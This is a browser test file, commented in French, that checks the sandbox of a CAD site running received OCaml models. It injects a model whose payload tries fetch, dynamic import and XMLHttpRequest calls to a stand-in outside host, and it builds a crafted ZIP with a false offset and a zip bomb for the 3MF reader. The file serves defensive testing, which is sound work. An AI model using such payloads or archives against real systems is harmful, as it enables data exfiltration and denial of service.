// Site public : un modèle .ml reçu de quelqu'un est un programme OCaml, exécuté dans le worker.
// Il ne doit ni parler au réseau, ni lire les fichiers insérés dans d'autres documents.
import { test, expect } from './fixtures.js';
import zlib from 'node:zlib';
import { readMesh } from '../web/site/mesh_read.js';
import { open, triangles } from './lib.js';

const model = (js) => `open Cad
external ev : string -> int = "caml_js_eval_string"
let n = ev ${JSON.stringify(js)}
let model : Shape.t Doc.t =
  Doc.return (Shape.cube (Geom.V3.v (float_of_int n) 10. 10.))
`;
const openModel = (page, js) => page.locator('#open-file').setInputFiles({ name: 'recu.ml', mimeType: 'text/plain', buffer: Buffer.from(model(js)) });
const width = (page) => page.evaluate(() => { const g = window.camlcadView.part?.geometry; if (!g) return 0; g.computeBoundingBox(); return Math.round(g.boundingBox.max.x - g.boundingBox.min.x); });

test('un modèle ouvert ne peut rien envoyer sur le réseau', async ({ page, context }) => {
  const sent = [];
  await context.route('https://ailleurs.test/**', (r) => { sent.push(r.request().url()); return r.fulfill({ body: '', headers: { 'access-control-allow-origin': '*' } }); });
  await open(page, 'nouveau');
  await openModel(page, "(fetch('https://ailleurs.test/fetch').catch(() => 0), import('https://ailleurs.test/import.js').catch(() => 0), (() => { try { const x = new XMLHttpRequest(); x.open('GET', 'https://ailleurs.test/xhr'); x.send(); } catch {} })(), 23)");
  await expect.poll(() => width(page)).toBe(23); // le modèle s'est bien exécuté
  await page.waitForTimeout(500);
  expect(sent).toEqual([]);
});

test('un modèle ouvert ne voit pas les fichiers gardés par le navigateur', async ({ page }) => {
  await open(page, 'nouveau');
  await openModel(page, "(typeof indexedDB === 'undefined' && typeof caches === 'undefined' ? 31 : 13)");
  await expect.poll(() => width(page)).toBe(31);
  expect(await triangles(page)).toBe(12);
});

// Archive ZIP d'un seul fichier « m.model » ; [at] : position annoncée de ce fichier.
function zip(body, at = 0) {
  const c = zlib.deflateRawSync(body), n = Buffer.from('m.model'), local = Buffer.alloc(30), dir = Buffer.alloc(46), end = Buffer.alloc(22);
  local.writeUInt32LE(0x04034b50); local.writeUInt16LE(n.length, 26);
  dir.writeUInt32LE(0x02014b50); dir.writeUInt16LE(8, 10); dir.writeUInt32LE(c.length, 20); dir.writeUInt16LE(n.length, 28); dir.writeUInt32LE(at, 42);
  end.writeUInt32LE(0x06054b50); end.writeUInt16LE(1, 10); end.writeUInt32LE(30 + n.length + c.length, 16);
  return new Uint8Array(Buffer.concat([local, n, c, dir, n, end]));
}
test('3MF piégé ou abîmé : refusé avec un message, sans remplir la mémoire', async () => {
  await expect(readMesh('a.3mf', zip(Buffer.from('<model/>'), 9e8))).rejects.toThrow('3MF abîmé');
  await expect(readMesh('b.3mf', zip(Buffer.alloc(520 * 2 ** 20)))).rejects.toThrow('3MF trop gros'); // 0,5 Mo sur le disque
});
